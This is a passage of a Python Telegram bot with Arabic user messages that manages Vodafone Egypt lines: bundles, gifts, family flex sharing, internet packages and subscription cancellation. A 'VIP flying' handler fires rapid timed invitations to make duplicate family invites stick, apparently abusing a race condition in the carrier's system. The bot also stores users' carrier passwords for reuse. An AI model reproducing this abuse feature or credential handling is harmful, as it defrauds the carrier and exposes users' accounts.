        InlineKeyboardMarkup(rows),
    )


async def action_book_offer(update: Update, user_id: int, index: int) -> None:
    offers = ctx_get(user_id, "discount_offers") or []
    if index >= len(offers):
        await answer_callback(update, "العرض غير متاح.", alert=True)
        return
    offer = offers[index]
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    save_scheduled_discount(user_id, user["phone"], offer, "12:01")
    log_activity(user_id, "discount_booked", offer.get("name", ""))
    await send_message(
        update,
        user_id,
        f"✅ *تم حجز الخصم*\n━━━━━━━━━━━━━━━━━━\n"
        f"🎁 {offer.get('name','عرض')}\n"
        f"📱 {user['phone']}\n"
        f"⏰ التنفيذ: *12:01* يومياً\n\n"
        f"هيوصلك إشعار بالنتيجة أول ما يتنفذ.",
        InlineKeyboardMarkup([[back_button("sec_packages")], [back_button()]]),
    )


# ==============================================================================
#  7.8  فليكس 260 / 21000 / نوت / ريح بالك
# ==============================================================================
@single_flight("flex260")
async def action_flex260(update: Update, user_id: int, phone: str, password: str) -> None:
    await typing(update)
    result = await activate_flex_260_20(phone, password)
    await send_message(
        update,
        user_id,
        result.get("message", ""),
        InlineKeyboardMarkup([[back_button("sec_packages")]]),
    )


@single_flight("note15")
async def action_note15(update: Update, user_id: int, phone: str, password: str) -> None:
    await typing(update)
    result = await process_note_flex_15(phone, password)
    await send_message(
        update, user_id, result.get("message", ""), InlineKeyboardMarkup([[back_button("sec_packages")]])
    )


@single_flight("riha")
async def action_riha(update: Update, user_id: int, phone: str, password: str) -> None:
    await typing(update)
    await send_message(update, user_id, "⏳ جاري تحويل الخط لنظام ريح بالك (14 قرش)...")
    result = await execute_riha_balak_offer(phone, password)
    await send_message(
        update, user_id, result.get("message", ""), InlineKeyboardMarkup([[back_button("sec_packages")]])
    )


@single_flight("flex21000")
async def action_flex21000(update: Update, user_id: int) -> None:
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    await typing(update)
    result = await activate_flex_21000(user["access_token"], user["phone"])
    await send_message(
        update, user_id, result.get("message", ""), InlineKeyboardMarkup([[back_button("sec_packages")]])
    )


async def action_rollover(update: Update, user_id: int) -> None:
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    await typing(update)
    msg = await add_two_days(user["access_token"], user["phone"])
    await send_message(update, user_id, msg, InlineKeyboardMarkup([[back_button("sec_packages")]]))


async def action_autorenew(update: Update, user_id: int) -> None:
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    await typing(update)
    result = await renew_flex_bundle(user["access_token"], user["phone"])
    await send_message(
        update, user_id, result.get("message", ""), InlineKeyboardMarkup([[back_button("sec_packages")]])
    )


async def action_365(update: Update, user_id: int) -> None:
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    await typing(update)
    offers = await get_365_offers(user["access_token"], user["phone"])
    if not offers:
        await send_message(
            update, user_id, "ℹ️ مفيش عروض 365 متاحة حالياً.",
            InlineKeyboardMarkup([[back_button("sec_packages")]]),
        )
        return
    ctx_set(user_id, "offers_365", offers)

    # بناء نص تفصيلي للعروض مع السعر وكود الاسترداد والوصف
    lines = ["🎯 *عروض 365 المتاحة*", "━━━━━━━━━━━━━━━━━━"]
    rows = []
    for i, o in enumerate(offers[:12]):
        name = str(o.get("name") or "عرض غير مسمى")[:35]
        price = o.get("price")
        price_str = f"{price} جنيه" if price is not None else "سعر غير محدد"
        redemption = o.get("redemption_code") or ""
        redemption_str = f"\n🔢 كود التفعيل: `{redemption}`" if redemption else ""
        desc = str(o.get("raw", {}).get("description") or o.get("raw", {}).get("ShortScript_Assignment") or "")[:60]
        desc_str = f"\n📝 {desc}" if desc else ""
        lines.append(
            f"{i+1}. *{name}*\n"
            f"   💰 السعر: {price_str}{redemption_str}{desc_str}"
        )
        rows.append([InlineKeyboardButton(f"✅ اختيار: {name[:22]}", callback_data=f"o365_buy:{i}")])
    lines.append("━━━━━━━━━━━━━━━━━━")
    lines.append("اختر العرض اللي عايز تشترك فيه من الأزرار بالأسفل 👇")
    rows.append([back_button("sec_packages")])
    await send_message(
        update, user_id, "\n".join(lines), InlineKeyboardMarkup(rows)
    )


async def action_ora(update: Update, user_id: int) -> None:
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    password = await ensure_password(update, user_id, user["phone"], "ora", {})
    if not password:
        return
    await typing(update)
    await send_message(update, user_id, "🎁 جاري تفعيل 6 هدايا فودافون...")
    result = await redeem_vodafone_gifts(user["phone"], password, 6)
    await send_message(
        update, user_id, result.get("message", ""), InlineKeyboardMarkup([[back_button("sec_packages")]])
    )


async def action_gifts(update: Update, user_id: int) -> None:
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    await typing(update)
    gifts = await get_available_gifts(user["access_token"], user["phone"])
    if not gifts:
        await send_message(
            update, user_id, "ℹ️ مفيش هدايا متاحة دلوقتي.",
            InlineKeyboardMarkup([[back_button("sec_packages")]]),
        )
        return
    ctx_set(user_id, "gifts", gifts)
    rows = [
        [InlineKeyboardButton(f"🎀 {g['name'][:30]}", callback_data=f"gift_buy:{i}")]
        for i, g in enumerate(gifts[:12])
    ]
    rows.append([back_button("sec_packages")])
    await send_message(update, user_id, "🎀 *الهدايا المتاحة*\nاختار هدية 👇", InlineKeyboardMarkup(rows))


async def action_note_loan(update: Update, user_id: int) -> None:
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    await typing(update)
    result = await request_note_package_loan(user["access_token"], user["phone"])
    await send_message(
        update, user_id, result.get("message", ""), InlineKeyboardMarkup([[back_button("sec_packages")]])
    )


# ==============================================================================
#  7.9  تحويل النظام
# ==============================================================================
#  القسم 7 (ب) : معالجات العيلة والإنترنت والخط والأدوات والحساب
# ==============================================================================


# ==============================================================================
#  7.10  العيلة — لوحة التحكم
# ==============================================================================
async def action_family_dashboard(update: Update, user_id: int) -> None:
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    await typing(update)
    try:
        fam = await get_family_members(user["access_token"], user["phone"])
    except Exception as exc:  # noqa: BLE001
        await send_message(
            update, user_id, f"❌ {exc}", InlineKeyboardMarkup([[back_button("sec_family")]])
        )
        return

    owner = await get_family_owner(user["access_token"], user["phone"])
    remaining = await get_owner_remaining(user["access_token"], user["phone"])
    active = fam.get("active", [])
    pending = fam.get("pending", [])

    lines = [
        "👨‍👩‍👧‍👦 *لوحة عيلة فليكس*",
        "━━━━━━━━━━━━━━━━━━━━━━",
        f"👑 صاحب العيلة: `{owner or 'غير محدد'}`",
        f"📱 رقمك: `{user['phone']}`",
        f"📊 فليكس المالك المتبقي: *{fmt_money(remaining) if remaining is not None else '—'}*",
        f"👥 أعضاء نشطين: *{len(active)}*",
        f"📨 دعوات معلّقة: *{len(pending)}*",
        "━━━━━━━━━━━━━━━━━━━━━━",
    ]
    if active:
        lines.append("🟢 *الأعضاء النشطين:*")
        for m in active:
            flex = f" — {m['flex']} فليكس" if m.get("flex") else ""
            lines.append(f"• `{m['phone']}`{flex}")
    else:
        lines.append("ℹ️ مفيش أعضاء نشطين حالياً.")

    if pending:
        lines.append("\n🟡 *دعوات معلّقة:*")
        for p in pending:
            lines.append(f"• `{p['phone']}` — {p.get('count', 1)} دعوة")

    rows = [
        [
            InlineKeyboardButton("➕ دعوة عضو", callback_data="fam_invite"),
            InlineKeyboardButton("🚀 طيران VIP", callback_data="fam_flying"),
        ],
        [
            InlineKeyboardButton("🗑️ حذف عضو", callback_data="fam_remove"),
            InlineKeyboardButton("📈 تعديل نسبة", callback_data="fam_quota"),
        ],
        [InlineKeyboardButton("🔄 تحديث", callback_data="fam_dashboard")],
        [back_button("sec_family")],
    ]
    await send_message(update, user_id, "\n".join(lines), InlineKeyboardMarkup(rows))


# ==============================================================================
#  7.11  العيلة — دعوة عضو
# ==============================================================================
async def start_family_invite(update: Update, user_id: int) -> None:
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    set_state(user_id, "fam_invite_phone")
    await send_message(
        update,
        user_id,
        "➕ *دعوة عضو جديد*\n━━━━━━━━━━━━━━━━━━\n"
        "ابعت رقم العضو اللي عايز تضيفه (11 رقم):",
        InlineKeyboardMarkup([[cancel_button()]]),
    )


async def handle_fam_invite_phone(update: Update, user_id: int, text: str) -> None:
    ok, phone_or_err = validate_phone(text)
    if not ok:
        await send_message(update, user_id, phone_or_err, InlineKeyboardMarkup([[cancel_button()]]))
        return
    set_state(user_id, "fam_invite_pct", member=phone_or_err)
    await send_message(
        update,
        user_id,
        f"📱 العضو: `{phone_or_err}`\n\n"
        "📊 ابعت نسبة الفليكس اللي عايز تديله (مثال: 10 أو 20 أو 40):",
        InlineKeyboardMarkup(
            [
                [
                    InlineKeyboardButton("10%", callback_data="pct:10"),
                    InlineKeyboardButton("20%", callback_data="pct:20"),
                    InlineKeyboardButton("40%", callback_data="pct:40"),
                ],
                [cancel_button()],
            ]
        ),
    )


async def handle_fam_invite_pct(update: Update, user_id: int, text: str, data: Dict[str, Any]) -> None:
    member = data.get("member")
    if not member:
        clear_state(user_id)
        await show_main_menu(update, user_id)
        return
    try:
        pct = int(re.sub(r"\D", "", text))
    except Exception:
        await send_message(update, user_id, "❌ ابعت رقم النسبة (1-100).")
        return
    if not 1 <= pct <= 100:
        await send_message(update, user_id, "❌ النسبة لازم تكون بين 1 و 100.")
        return

    clear_state(user_id)
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return

    await typing(update)
    await send_message(update, user_id, f"⏳ جاري إرسال دعوة لـ `{member}` بنسبة {pct}%...")
    success = await send_invitation(user["access_token"], user["phone"], member, pct)
    log_activity(user_id, "family_invite", f"{mask_phone(member)} {pct}% => {success}")
    await send_message(
        update,
        user_id,
        ("✅ تم إرسال الدعوة بنجاح.\nالعضو لازم يقبلها من تطبيق أنا فودافون." if success
         else "❌ فشل إرسال الدعوة. تأكد إن الرقم مش عضو بالفعل وإن عندك مساحة."),
        InlineKeyboardMarkup([[InlineKeyboardButton("📊 لوحة العيلة", callback_data="fam_dashboard")], [back_button("sec_family")]]),
    )


# ==============================================================================
#  7.12  العيلة — الطيران المتقدم (VIP)
# ==============================================================================
async def start_family_flying(update: Update, user_id: int) -> None:
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    set_state(user_id, "fam_flying_phone")
    await send_message(
        update,
        user_id,
        "🚀 *الطيران المتقدم VIP*\n━━━━━━━━━━━━━━━━━━\n"
        "ده بيبعت دعوات متتالية بسرعة (Micro-Jitter) عشان تعلّق الدعوتين.\n\n"
        "ابعت رقم العضو:",
        InlineKeyboardMarkup([[cancel_button()]]),
    )


async def handle_fam_flying_phone(update: Update, user_id: int, text: str) -> None:
    ok, phone_or_err = validate_phone(text)
    if not ok:
        await send_message(update, user_id, phone_or_err, InlineKeyboardMarkup([[cancel_button()]]))
        return
    set_state(user_id, "fam_flying_pct", member=phone_or_err)
    await send_message(
        update,
        user_id,
        f"📱 العضو: `{phone_or_err}`\n📊 ابعت النسبة (10/20/40):",
        InlineKeyboardMarkup(
            [
                [
                    InlineKeyboardButton("10%", callback_data="fpct:10"),
                    InlineKeyboardButton("20%", callback_data="fpct:20"),
                    InlineKeyboardButton("40%", callback_data="fpct:40"),
                ],
                [cancel_button()],
            ]
        ),
    )


async def handle_fam_flying_pct(update: Update, user_id: int, text: str, data: Dict[str, Any]) -> None:
    member = data.get("member")
    try:
        pct = int(re.sub(r"\D", "", text))
    except Exception:
        await send_message(update, user_id, "❌ ابعت رقم النسبة.")
        return
    set_state(user_id, "fam_flying_count", member=member, pct=pct)
    await send_message(
        update,
        user_id,
        f"📊 النسبة: {pct}%\n\n🔢 ابعت عدد المحاولات (من 2 لـ 8):",
        InlineKeyboardMarkup(
            [
                [
                    InlineKeyboardButton("2", callback_data="fcount:2"),
                    InlineKeyboardButton("4", callback_data="fcount:4"),
                    InlineKeyboardButton("6", callback_data="fcount:6"),
                ],
                [cancel_button()],
            ]
        ),
    )


async def handle_fam_flying_count(update: Update, user_id: int, text: str, data: Dict[str, Any]) -> None:
    member = data.get("member")
    pct = data.get("pct", 10)
    try:
        count = int(re.sub(r"\D", "", text))
    except Exception:
        await send_message(update, user_id, "❌ ابعت رقم صحيح.")
        return
    count = max(2, min(count, 8))
    clear_state(user_id)
    await run_family_flying(update, user_id, member, pct, count)


@single_flight("fam_flying")
async def run_family_flying(update: Update, user_id: int, member: str, pct: int, count: int) -> None:
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    password = get_saved_password(user_id, user["phone"])
    if not password:
        await send_message(
            update, user_id, "🔑 محتاج كلمة المرور. سجّل دخول تاني عشان نحفظها.",
            InlineKeyboardMarkup([[back_button("sec_family")]]),
        )
        return

    await typing(update)
    await send_message(update, user_id, f"🚀 جاري إطلاق {count} دعوة متتالية...")
    result = await vip_suspend_invites(user["phone"], member, password, pct, count)
    log_activity(user_id, "family_flying", f"{mask_phone(member)} => {result.get('ok')}")
    await send_message(
        update,
        user_id,
        f"🚀 *نتيجة الطيران المتقدم*\n━━━━━━━━━━━━━━━━━━\n{result.get('message','')}",
        InlineKeyboardMarkup(
            [[InlineKeyboardButton("📊 لوحة العيلة", callback_data="fam_dashboard")], [back_button("sec_family")]]
        ),
    )


# ==============================================================================
#  7.13  العيلة — قبول / إلغاء / حذف / نسبة
# ==============================================================================
async def start_family_accept(update: Update, user_id: int) -> None:
    set_state(user_id, "fam_accept_owner")
    await send_message(
        update, user_id,
        "✅ *قبول دعوة عيلة*\nابعت رقم صاحب العيلة اللي دعاك:",
        InlineKeyboardMarkup([[cancel_button()]]),
    )


async def handle_fam_accept(update: Update, user_id: int, text: str) -> None:
    ok, owner_or_err = validate_phone(text)
    if not ok:
        await send_message(update, user_id, owner_or_err, InlineKeyboardMarkup([[cancel_button()]]))
        return
    clear_state(user_id)
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    await typing(update)
    success = await accept_invitation(user["access_token"], user["phone"], owner_or_err)
    await send_message(
        update, user_id,
        "✅ تم قبول الدعوة، بقت عضو في العيلة 🎉" if success else "❌ فشل قبول الدعوة. تأكد من رقم صاحب العيلة.",
        InlineKeyboardMarkup([[back_button("sec_family")]]),
    )


async def start_family_cancel(update: Update, user_id: int) -> None:
    set_state(user_id, "fam_cancel_phone")
    await send_message(
        update, user_id, "❌ *إلغاء دعوة*\nابعت رقم العضو اللي عايز تلغي دعوته:",
        InlineKeyboardMarkup([[cancel_button()]]),
    )


async def handle_fam_cancel(update: Update, user_id: int, text: str) -> None:
    ok, member_or_err = validate_phone(text)
    if not ok:
        await send_message(update, user_id, member_or_err, InlineKeyboardMarkup([[cancel_button()]]))
        return
    clear_state(user_id)
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    await typing(update)
    success = await cancel_invitation(user["access_token"], user["phone"], member_or_err)
    await send_message(
        update, user_id,
        "✅ تم إلغاء الدعوة." if success else "❌ فشل إلغاء الدعوة.",
        InlineKeyboardMarkup([[back_button("sec_family")]]),
    )


async def start_family_remove(update: Update, user_id: int) -> None:
    set_state(user_id, "fam_remove_phone")
    await send_message(
        update, user_id, "🗑️ *حذف عضو*\nابعت رقم العضو اللي عايز تحذفه من العيلة:",
        InlineKeyboardMarkup([[cancel_button()]]),
    )


async def handle_fam_remove(update: Update, user_id: int, text: str) -> None:
    ok, member_or_err = validate_phone(text)
    if not ok:
        await send_message(update, user_id, member_or_err, InlineKeyboardMarkup([[cancel_button()]]))
        return
    clear_state(user_id)
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    await typing(update)
    success = await remove_member(user["access_token"], user["phone"], member_or_err)
    await send_message(
        update, user_id,
        f"✅ تم حذف `{member_or_err}` من العيلة." if success else "❌ فشل حذف العضو.",
        InlineKeyboardMarkup([[back_button("sec_family")]]),
    )


async def start_family_quota(update: Update, user_id: int) -> None:
    set_state(user_id, "fam_quota_phone")
    await send_message(
        update, user_id, "📈 *تعديل نسبة عضو*\nابعت رقم العضو:",
        InlineKeyboardMarkup([[cancel_button()]]),
    )


async def handle_fam_quota_phone(update: Update, user_id: int, text: str) -> None:
    ok, member_or_err = validate_phone(text)
    if not ok:
        await send_message(update, user_id, member_or_err, InlineKeyboardMarkup([[cancel_button()]]))
        return
    set_state(user_id, "fam_quota_pct", member=member_or_err)
    await send_message(
        update, user_id,
        f"📱 العضو: `{member_or_err}`\n📊 ابعت النسبة الجديدة:",
        InlineKeyboardMarkup(
            [
                [
                    InlineKeyboardButton("10%", callback_data="qpct:10"),
                    InlineKeyboardButton("20%", callback_data="qpct:20"),
                    InlineKeyboardButton("40%", callback_data="qpct:40"),
                ],
                [cancel_button()],
            ]
        ),
    )


async def handle_fam_quota_pct(update: Update, user_id: int, text: str, data: Dict[str, Any]) -> None:
    member = data.get("member")
    try:
        pct = int(re.sub(r"\D", "", text))
    except Exception:
        await send_message(update, user_id, "❌ ابعت رقم النسبة.")
        return
    clear_state(user_id)
    user = get_user(user_id)
    if not user or not member:
        await show_main_menu(update, user_id)
        return
    await typing(update)
    success = await update_quota(user["access_token"], user["phone"], member, pct)
    await send_message(
        update, user_id,
        f"✅ تم تعديل نسبة `{member}` لـ {pct}%." if success else "❌ فشل تعديل النسبة.",
        InlineKeyboardMarkup([[back_button("sec_family")]]),
    )


async def action_family_add2days(update: Update, user_id: int) -> None:
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    await typing(update)
    msg = await add_two_days(user["access_token"], user["phone"])
    await send_message(update, user_id, msg, InlineKeyboardMarkup([[back_button("sec_family")]]))


# ==============================================================================
#  7.14  الإنترنت
# ==============================================================================
async def show_internet_packages(update: Update, user_id: int, kind: str) -> None:
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    labels = {"plus": "Plus", "extreme": "Extreme", "apps": "التطبيقات", "mi": "MI"}
    await typing(update)
    packages = await get_internet_packages(user["access_token"], user["phone"], kind)
    if not packages:
        await send_message(
            update, user_id,
            f"ℹ️ مفيش باقات {labels.get(kind, kind)} متاحة حالياً لخطك.",
            InlineKeyboardMarkup([[back_button("sec_internet")]]),
        )
        return

    ctx_set(user_id, f"pkgs_{kind}", packages)
    rows = []
    for idx, p in enumerate(packages[:12]):
        price = f" — {p['price']} ج.م" if p.get("price") else ""
        rows.append([InlineKeyboardButton(f"📦 {p['name'][:30]}{price}", callback_data=f"net_buy:{kind}:{idx}")])
    rows.append([back_button("sec_internet")])
    await send_message(
        update, user_id,
        f"🌐 *باقات {labels.get(kind, kind)}*\n━━━━━━━━━━━━━━━━━━\nاختار الباقة 👇",
        InlineKeyboardMarkup(rows),
    )


@single_flight("net_buy")
async def action_internet_buy(update: Update, user_id: int, kind: str, index: int) -> None:
    packages = ctx_get(user_id, f"pkgs_{kind}") or []
    if index >= len(packages):
        await answer_callback(update, "الباقة غير متاحة.", alert=True)
        return
    package = packages[index]
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    await typing(update)
    await send_message(update, user_id, f"⏳ جاري تفعيل *{package['name']}*...")
    result = await activate_internet_package(user["access_token"], user["phone"], package)
    log_activity(user_id, "internet_buy", f"{package['name']} => {result.get('success')}")
    ctx_pop(user_id, "dash")
    await send_message(
        update, user_id, result.get("message", ""),
        InlineKeyboardMarkup([[back_button("sec_internet")], [back_button()]]),
    )


async def action_mi_second_month(update: Update, user_id: int) -> None:
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    await typing(update)
    offer = await get_mi_offer(user["access_token"], user["phone"])
    if not offer:
        await send_message(
            update, user_id, "ℹ️ مفيش عرض MI متاح للخط حالياً.",
            InlineKeyboardMarkup([[back_button("sec_internet")]]),
        )
        return
    price = (offer.get("price_info") or {}).get("amountToPay", "—")
    ctx_set(user_id, "mi_offer", offer)
    await send_message(
        update,
        user_id,
        f"🎁 *عرض MI — الشهر التاني*\n━━━━━━━━━━━━━━━━━━\n"
        f"🆔 {offer.get('id')}\n💰 السعر: {price}\n📅 التجديد: {offer.get('renewal_date') or '—'}\n\n"
        f"تحب تفعّله؟",
        InlineKeyboardMarkup(
            [[InlineKeyboardButton("✅ تفعيل", callback_data="mi_activate")], [back_button("sec_internet")]]
        ),
    )


@single_flight("mi_activate")
async def action_mi_activate(update: Update, user_id: int) -> None:
    user = get_user(user_id)
    if not user:
        return
    await typing(update)
    offer = ctx_get(user_id, "mi_offer")
    if not isinstance(offer, dict) or not offer.get("encProductId"):
        offer = await get_mi_offer(user["access_token"], user["phone"])
    if not offer:
        await send_message(update, user_id, "❌ العرض مش متاح.", InlineKeyboardMarkup([[back_button("sec_internet")]]))
        return
    result = await activate_mi_offer(user["access_token"], user["phone"], offer)
    await send_message(
        update, user_id, result.get("message", ""), InlineKeyboardMarkup([[back_button("sec_internet")]])
    )


async def action_usage_report(update: Update, user_id: int) -> None:
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    await typing(update)
    result = await get_usage_report(user["access_token"], user["phone"])
    if not result.get("success"):
        await send_message(update, user_id, result.get("message", "❌"), InlineKeyboardMarkup([[back_button("sec_internet")]]))
        return
    buckets = result.get("buckets") or []
    if not buckets:
        text = "ℹ️ مفيش بيانات استهلاك متاحة."
    else:
        lines = ["📊 *تقرير استهلاك الإنترنت*", "━━━━━━━━━━━━━━━━━━"]
        for b in buckets:
            rem = fmt_money(b["remaining"]) if b.get("remaining") is not None else "—"
            tot = fmt_money(b["total"]) if b.get("total") is not None else "—"
            lines.append(f"• {b['name'][:28]}: *{rem}* / {tot} {b.get('unit') or ''}")
        text = "\n".join(lines)
    await send_message(update, user_id, text, InlineKeyboardMarkup([[back_button("sec_internet")]]))


async def action_existing_internet(update: Update, user_id: int) -> None:
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    await typing(update)
    items = await get_active_internet_packages(user["access_token"], user["phone"])
    if not items:
        await send_message(
            update, user_id, "ℹ️ مفيش باقات إنترنت نشطة ظاهرة.",
            InlineKeyboardMarkup([[back_button("sec_internet")]]),
        )
        return
    lines = ["📦 *باقات الإنترنت النشطة*", "━━━━━━━━━━━━━━━━━━"]
    rows = []
    for i, it in enumerate(items[:12]):
        lines.append(f"• {it['name'][:35]}")
        rows.append([InlineKeyboardButton(f"❌ إلغاء: {it['name'][:22]}", callback_data=f"net_cancel:{i}")])
    ctx_set(user_id, "net_active", items)
    rows.append([back_button("sec_internet")])
    await send_message(update, user_id, "\n".join(lines), InlineKeyboardMarkup(rows))


async def action_net_cancel(update: Update, user_id: int, index: int) -> None:
    items = ctx_get(user_id, "net_active") or []
    if index >= len(items):
        await answer_callback(update, "غير متاح.", alert=True)
        return
    user = get_user(user_id)
    if not user:
        return
    await typing(update)
    result = await cancel_internet_package(
        user["access_token"],
        user["phone"],
        items[index]["id"],
        items[index].get("encProductId") or "",
    )
    await send_message(
        update, user_id, result.get("message", ""), InlineKeyboardMarkup([[back_button("sec_internet")]])
    )


# ==============================================================================
#  7.15  الخط والرصيد
# ==============================================================================
async def action_line_report(update: Update, user_id: int) -> None:
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    await typing(update)
    r = await get_full_report(user["access_token"], user["phone"])
    lines = [
        "📋 *التقرير الشامل للخط*",
        "━━━━━━━━━━━━━━━━━━━━━━",
        f"👤 الاسم: *{r.get('name') or '—'}*",
        f"📱 الرقم: `{r.get('phone')}`",
        f"🧬 النظام: {r.get('system') or '—'}",
        f"💰 الرصيد: *{fmt_money(r['balance']) if r.get('balance') is not None else '—'}* ج.م",
        f"📊 الفليكس: *{fmt_money(r['flex']) if r.get('flex') is not None else '—'}*",
        f"💳 المستحق: *{fmt_money(r['due']) if r.get('due') is not None else '0.00'}*",
        f"📦 عدد الاشتراكات: *{len(r.get('subscriptions') or [])}*",
    ]
    total_flex = _num(r.get("total_flex"))
    flex_now = _num(r.get("flex"))
    if total_flex and flex_now is not None and total_flex > 0:
        used_pct = max(0.0, min(100.0, (1.0 - flex_now / total_flex) * 100.0))
        lines.append(f"📈 الاستهلاك: {progress_bar(used_pct)}")
    if r.get("renewal") and r.get("renewal") != "غير متاح":
        days_left = r.get("days_left")
        days_text = f" (باقي {days_left} يوم)" if isinstance(days_left, int) else ""
        lines.append(f"🔄 التجديد: *{r['renewal']}*{days_text}")
    if r.get("loyalty_points") is not None:
        points_line = f"🎁 النقاط: *{fmt_money(r['loyalty_points'])}*"
        if r.get("loyalty_egp") is not None:
            points_line += f" (≈ {fmt_money(r['loyalty_egp'])} ج.م)"
        lines.append(points_line)
    if r.get("buckets"):
        lines.append("━━━━━━━━━━━━━━━━━━━━━━")
        lines.append("📈 *الباقات:*")
        for b in r["buckets"][:8]:
            lines.append(f"• {b['name'][:26]}: {fmt_money(b['amount'])} {b.get('unit') or ''}")
    await send_message(update, user_id, "\n".join(lines), InlineKeyboardMarkup([[back_button("sec_line")]]))


async def action_line_info(update: Update, user_id: int) -> None:
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    await typing(update)
    info = await get_line_info(user["access_token"], user["phone"])
    if not info.get("success"):
        await send_message(update, user_id, f"❌ {info.get('message','')}", InlineKeyboardMarkup([[back_button("sec_line")]]))
        return
    text = (
        "ℹ️ *معلومات الخط*\n━━━━━━━━━━━━━━━━━━\n"
        f"👤 الاسم: *{info.get('full_name') or '—'}*\n"
        f"📱 الرقم: `{info.get('msisdn')}`\n"
        f"📧 الإيميل: {info.get('email') or '—'}\n"
        f"🏠 العنوان: {info.get('address') or '—'}\n"
        f"🎂 الميلاد: {format_ts_to_date(info.get('birth_date')) or '—'}\n"
        f"🚻 النوع: {_gender_label(info.get('gender'))}\n"
        f"🖼️ الصورة: `{info.get('avatar') or '—'}`"
    )
    await send_message(
        update, user_id, text,
        InlineKeyboardMarkup(
            [
                [InlineKeyboardButton("👤 تعديل الملف الشخصي", callback_data="sec_profile")],
                [back_button("sec_line")],
            ]
        ),
    )


async def action_line_subs(update: Update, user_id: int) -> None:
    """اشتراكاتك — كل الباقات منظمة، وإلغاء كل باقة يحتاج تأكيد."""
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    await typing(update)
    # نحدّث التوكن قبل استدعاء فودافون لمنع 404/401 بسبب توكن قديم.
    await ensure_fresh_token(user_id)
    user = get_user(user_id) or user
    ok, data = await get_subscriptions(user["access_token"], user["phone"])
    if not ok:
        await send_message(update, user_id, f"❌ {data}", InlineKeyboardMarkup([[back_button("sec_line")]]))
        return

    subs = parse_subscriptions(data)
    ctx_set(user_id, "subs", subs)
    if not subs:
        await send_message(
            update,
            user_id,
            "📦 اشتراكاتك\n━━━━━━━━━━━━━━━━━━\nℹ️ مفيش اشتراكات نشطة ظاهرة.",
            InlineKeyboardMarkup([[back_button("sec_line")]]),
        )
        return

    lines = [
        "📦 اشتراكاتك",
        "━━━━━━━━━━━━━━━━━━",
        f"عدد الباقات: {len(subs)}",
        "",
    ]
    rows = []
    for i, s in enumerate(subs, start=1):
        lines.append(f"{i}) {s['name']}")
        lines.append(f"   الحالة: {s['status']}")
        if s.get("type"):
            lines.append(f"   النوع: {s['type']}")
        if s.get("id"):
            lines.append(f"   المعرّف: {s['id']}")
        if s.get("enc_product_id"):
            lines.append("   قابل للإلغاء: نعم")
        else:
            lines.append("   قابل للإلغاء: لا يوجد encProductId")
        lines.append("")
        rows.append(
            [
                InlineKeyboardButton(
                    f"❌ إلغاء {str(s['name'])[:24]}",
                    callback_data=f"sub_cancel:{i - 1}",
                )
            ]
        )

    lines.append("━━━━━━━━━━━━━━━━━━")
    lines.append("⚠️ الإلغاء نهائي، ومفيش أي إلغاء من غير تأكيد.")
    rows.append([back_button("sec_line")])
    await send_message(update, user_id, "\n".join(lines).strip(), InlineKeyboardMarkup(rows))


async def action_sub_cancel_ask(update: Update, user_id: int, index: int) -> None:
    """شاشة تأكيد إلغاء باقة قبل أي طلب حقيقي لفودافون."""
    subs = ctx_get(user_id, "subs") or []
    if index < 0 or index >= len(subs):
        await answer_callback(update, "غير متاح. افتح اشتراكاتك من جديد.", alert=True)
        return
    sub = subs[index]
    can_cancel = bool(sub.get("id") or sub.get("enc_product_id"))
    text = (
        "⚠️ تأكيد إلغاء الباقة\n"
        "━━━━━━━━━━━━━━━━━━\n"
        f"الباقة: {sub.get('name') or '—'}\n"
        f"الحالة: {sub.get('status') or '—'}\n"
        f"المعرّف: {sub.get('id') or '—'}\n"
        f"encProductId: {'موجود' if sub.get('enc_product_id') else 'غير متاح'}\n"
        "━━━━━━━━━━━━━━━━━━\n"
        "❗ العملية نهائية، ومش ممكن التراجع عنها بعد التنفيذ.\n"
        "هل متأكد إنك عايز تطلب الإلغاء؟"
    )
    rows = []
    if can_cancel:
        rows.append([InlineKeyboardButton("✅ تأكيد الإلغاء", callback_data=f"sub_cancel_ok:{index}")])
    rows.append([InlineKeyboardButton("🔙 رجوع", callback_data="line_subs")])
    rows.append([InlineKeyboardButton("❌ إلغاء", callback_data="line_subs")])
    await send_message(update, user_id, text, InlineKeyboardMarkup(rows))


@single_flight("sub_cancel")
async def action_sub_cancel(update: Update, user_id: int, index: int) -> None:
    """التنفيذ الحقيقي للإلغاء — لا يتم استدعاؤه إلا من زر التأكيد."""
    subs = ctx_get(user_id, "subs") or []
    if index < 0 or index >= len(subs):
        await answer_callback(update, "غير متاح.", alert=True)
        return
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    await typing(update)
    await ensure_fresh_token(user_id)
    user = get_user(user_id) or user

    sub = subs[index]
    ok, msg = await cancel_subscription(
        user["access_token"],
        user["phone"],
        str(sub.get("id") or ""),
        enc_product_id=str(sub.get("enc_product_id") or ""),
